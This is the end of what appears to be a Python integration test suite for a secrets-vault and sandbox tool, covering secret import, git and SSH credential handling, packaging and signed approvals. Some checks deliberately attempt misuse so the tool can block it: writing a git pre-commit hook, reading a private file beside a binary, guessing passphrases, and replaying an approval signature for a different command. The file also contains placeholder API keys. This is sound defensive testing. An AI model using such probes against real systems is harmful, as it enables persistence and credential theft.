    cli("run", "--profile", "github", "--", "/nonexistent-binary")
    time.sleep(0.5)
    check(not glob.glob("/run/buttersauce-vault/sessions/*/proxy.sock"), "A04 failed launch leaves no session")
    e = {k: v for k, v in ENV.items() if k != "BSV_PASSPHRASE"}
    r = subprocess.run(["bsv", "list"], env=e, cwd=PROJ, stdin=subprocess.DEVNULL, capture_output=True, text=True, start_new_session=True)
    check(r.returncode == 0, "A26 list while unlocked needs no passphrase")
    open(PROJ + "/.env", "w").write("DEBUG=1\nANTHROPIC_API_KEY=sk-ant-ReproAnthropicKey0123456789\n")
    cli("import", "env", "--yes")
    os.remove(PROJ + "/.env")
    names = [s["name"] for s in ipc("List")["body"]["secrets"]]
    check("DEBUG" not in names and "ANTHROPIC_API_KEY" in names, "A22 .env import takes only recognized keys")
    g = os.path.join(WORK, "gitproj")
    os.mkdir(g)
    sh(["git", "init", "-q", g], check=True)
    gc = os.path.join(WORK, "gitconfig")
    open(gc, "w").write("[user]\n\tname = Repro\n\temail = repro@example.com\n")
    rc, _ = cli("run", "--profile", "github", "--", "sh", "-c", "echo x > .git/hooks/pre-commit", cwd=g)
    check(rc != 0 and not os.path.exists(g + "/.git/hooks/pre-commit"), "A07 .git/hooks is read-only")
    rc, _ = cli("run", "--profile", "github", "--", "git", "commit", "--allow-empty", "-m", "x", cwd=g, env={"GIT_CONFIG_GLOBAL": gc})
    check(rc == 0, "A21 git commit has an author identity")
    rc, out = cli("run", "--profile", "github", "--", "sh", "-c",
                  "printf 'protocol=https\\nhost=github.com\\n\\n' | git credential fill | grep -c '^password=ghp_BSV'", cwd=g)
    check(rc == 0, "A21 git credential helper supplies the phantom")
    rc, out = cli("run", "--profile", "pkg", "--", "node", "-e",
                  "fetch('https://registry.npmjs.org/x').then(r=>r.text()).then(console.log)")
    check("upstream-ok" in out, "A21 Node fetch uses the proxy")
    key = os.path.join(WORK, "id")
    sh(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", key], check=True)
    hostkey = open("/etc/ssh/ssh_host_ed25519_key.pub").read().split()
    kh = os.path.join(WORK, "kh")
    open(kh, "w").write("git.example.com %s %s\n" % (hostkey[0], hostkey[1]))
    rc, _ = cli("import", "ssh", key, "--yes", "--allow-ssh-host", "git.example.com:22", "--known-hosts", kh)
    rc2, out = cli("run", "--profile", "ssh", "--", "cat", "/run/bsv/known_hosts")
    check(rc == 0 and rc2 == 0 and "git.example.com" in out, "A25 pinned SSH host key and default hosts from the key")
    # A07: a binary outside /usr exposes only itself.
    dl = os.path.join(WORK, "downloads")
    os.mkdir(dl)
    open(dl + "/private.txt", "w").write("private")
    open(dl + "/tool", "w").write("#!/bin/sh\necho ran; cat %s/private.txt 2>/dev/null; exit 0\n" % dl)
    os.chmod(dl + "/tool", 0o755)
    rc, out = cli("run", "--profile", "github", "--", dl + "/tool")
    check(rc == 0 and "ran" in out and "private" not in out, "A07 external binary does not expose its directory")
    # A21: an nvm-style prefix and a rustup-style layout.
    pre = os.path.join(WORK, "nvm", "v99")
    os.makedirs(pre + "/bin")
    os.makedirs(pre + "/lib/node_modules/npm/bin")
    open(pre + "/lib/node_modules/npm/bin/cli.js", "w").write("#!/bin/sh\ncat %s/lib/node_modules/npm/data\n" % pre)
    open(pre + "/lib/node_modules/npm/data", "w").write("npm-prefix-ok\n")
    os.chmod(pre + "/lib/node_modules/npm/bin/cli.js", 0o755)
    os.symlink("../lib/node_modules/npm/bin/cli.js", pre + "/bin/npm")
    rc, out = cli("run", "--profile", "pkg", "--", "npm", env={"PATH": pre + "/bin:" + ENV["PATH"]})
    check(rc == 0 and "npm-prefix-ok" in out, "A21 npm from a user prefix starts")
    cb, ru = os.path.join(WORK, "cargo", "bin"), os.path.join(WORK, "rustup")
    os.makedirs(cb)
    os.mkdir(ru)
    open(ru + "/marker", "w").write("rustup-ok\n")
    open(cb + "/rustup", "w").write('#!/bin/sh\n[ "${0##*/}" = cargo ] && cat "$RUSTUP_HOME/marker"\n')
    os.chmod(cb + "/rustup", 0o755)
    os.symlink("rustup", cb + "/cargo")
    rc, out = cli("run", "--profile", "pkg", "--", "cargo", env={"PATH": cb + ":" + ENV["PATH"], "RUSTUP_HOME": ru})
    check(rc == 0 and "rustup-ok" in out, "A21 cargo from a rustup layout starts")
    rc, out = cli("drill", t=90)
    check(rc == 0 and "PASS" in out, "bsv drill passes")
    codes = [ipc("Unlock", passphrase="wrong-passphrase-%d" % i)["error"]["code"] for i in range(8)]
    check("RATE_LIMITED" in codes, "A09 repeated bad passphrases are rate limited")
    rx_packaging()
    rx_scope()


def rx_packaging():
    restrict = "/proc/sys/kernel/apparmor_restrict_unprivileged_userns"
    restricted = os.path.exists(restrict) and open(restrict).read().strip() == "1"
    check(restricted or not os.path.exists("/etc/apparmor.d/buttersauce-vault-bwrap"),
          "A10 no host-wide bwrap AppArmor profile on an unrestricted host")
    props = sh(["systemctl", "show", "buttersauce-vaultd", "-p", "MemoryMax", "-p", "LogsDirectory"]).stdout
    check("LogsDirectory=buttersauce-vault" in props and "MemoryMax=infinity" not in props,
          "A06/A14 service has a memory limit and a writable log directory")
    blob = open("/usr/bin/buttersauce-vaultd", "rb").read()
    check(not re.search(rb"/home/[a-z_][a-z0-9_-]*/(\.cargo|\.rustup|buttersauce)", blob), "A33 binaries embed no build home path")
    notices = "/usr/share/doc/buttersauce-vault/THIRD-PARTY-NOTICES.gz"
    check(os.path.exists(notices) and os.path.getsize(notices) > 1000, "A35 third-party notices shipped")
    d = os.path.join(WORK, "org")
    must("policy", "keygen", "--out-dir", d)
    open(d + "/p.toml", "w").write('org_id = "acme-eng"\npolicy_seq = 1\nmax_session_ttl_secs = 900\nforbid_github_ssh = true\n')
    rc, _ = cli("policy", "sign", "--input", d + "/p.toml", "--key", d + "/org.ed25519", "--out", d + "/p.bsvpolicy")
    check(rc == 0, "A14 documented policy example can be signed")
    open(d + "/p.toml", "a").write("issued_at = 1790000000\n")
    must("policy", "sign", "--input", d + "/p.toml", "--key", d + "/org.ed25519", "--out", d + "/p.bsvpolicy")
    try:
        r = sh(["sudo", "bsv", "enroll", "--non-interactive", "--org-pubkey", d + "/org-pubkey", "--policy", d + "/p.bsvpolicy"])
        active = (ipc("StatusJson")["body"].get("org_policy") or {}).get("org_id")
        check(r.returncode == 0 and active == "acme-eng", "N01 enrolled org policy is active in the packaged daemon")
    finally:
        sh(["sudo", "rm", "-f", "/etc/buttersauce-vault/org-pubkey", "/etc/buttersauce-vault/org-policy.bsvpolicy"])
    # A09: the test KDF switch must not affect a release daemon.
    sh(["sudo", "systemctl", "set-environment", "BSV_KDF_FAST=1"], check=True)
    try:
        reset(keys=False)
        must("init")
    finally:
        sh(["sudo", "systemctl", "unset-environment", "BSV_KDF_FAST"])
    sh(["sudo", "systemctl", "restart", "buttersauce-vaultd"], check=True)
    time.sleep(1)
    check(ipc("Unlock", passphrase=PASS)["ok"], "A09 BSV_KDF_FAST ignored by the release daemon")


def rx_scope():
    reset()
    approve = pair()

    def challenge(op, **kw):
        r = ipc(op, **kw)
        return r.get("body") or {}

    run = dict(profile="github", allow=[], argv0="git", cwd=PROJ, timeout_s=60)
    a = challenge("RunStart", argv=["git", "status"], **run)
    b = challenge("RunStart", argv=["git", "push", "--force"], **run)
    sa, sb = a.get("scope", {}), b.get("scope", {})
    check(bool(sa) and sa.get("payload_sha256") != sb.get("payload_sha256") and "status" in sa.get("path_or_ref", ""),
          "A08 run approval binds the full command line")
    item = lambda v: [{"name": "ant", "kind": "anthropic", "value": v}]
    i1 = challenge("Import", items=item("sk-ant-ReproAnthropicKey0123456789"))
    i2 = challenge("Import", items=item("sk-ant-OtherAnthropicKey0123456789"))
    h1, h2 = (i.get("scope", {}).get("payload_sha256") for i in (i1, i2))
    check(bool(h1) and h1 != h2, "A08 import approval binds the imported value")
    if a.get("encoded"):
        sig = sh(["bsv-approver", "sign", "--yes", "--key", approve["BSV_APPROVER_KEY"], a["encoded"]], env=ENV).stdout.strip()
        _, cid, kid, s = sig.split(".")
        appr = {"challenge_id": cid, "key_id": kid, "signature": s}
        check(not ipc("RunStart", argv=["git", "push", "--force"], approval=appr, **run)["ok"],
              "A08 signature for one command refused for another")
    else:
        check(False, "A08 signature for one command refused for another")


TESTS = {"r1": r1, "r2": r2, "r3": r3, "r4": r4, "r5": r5, "r6": r6, "r7": r7, "r8": r8, "rx": rx_extra}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("tests", nargs="*")
    ap.add_argument("--license")
    args = ap.parse_args()
    log("installed: " + sh(["dpkg-query", "-W", "buttersauce-vault"]).stdout.strip())
    bad = 0
    for name in args.tests or list(TESTS):
        failures.clear()
        log("== %s" % name)
        try:
            TESTS[name](args) if name == "r5" else TESTS[name]()
        except Exception as e:
            check(False, "aborted: %r" % e)
        log("RESULT %s %s (%d failed checks)" % (name, "FAIL" if failures else "PASS", len(failures)))
        bad += bool(failures)
    shutil.rmtree(WORK, ignore_errors=True)
    sys.exit(1 if bad else 0)


if __name__ == "__main__":
    main()
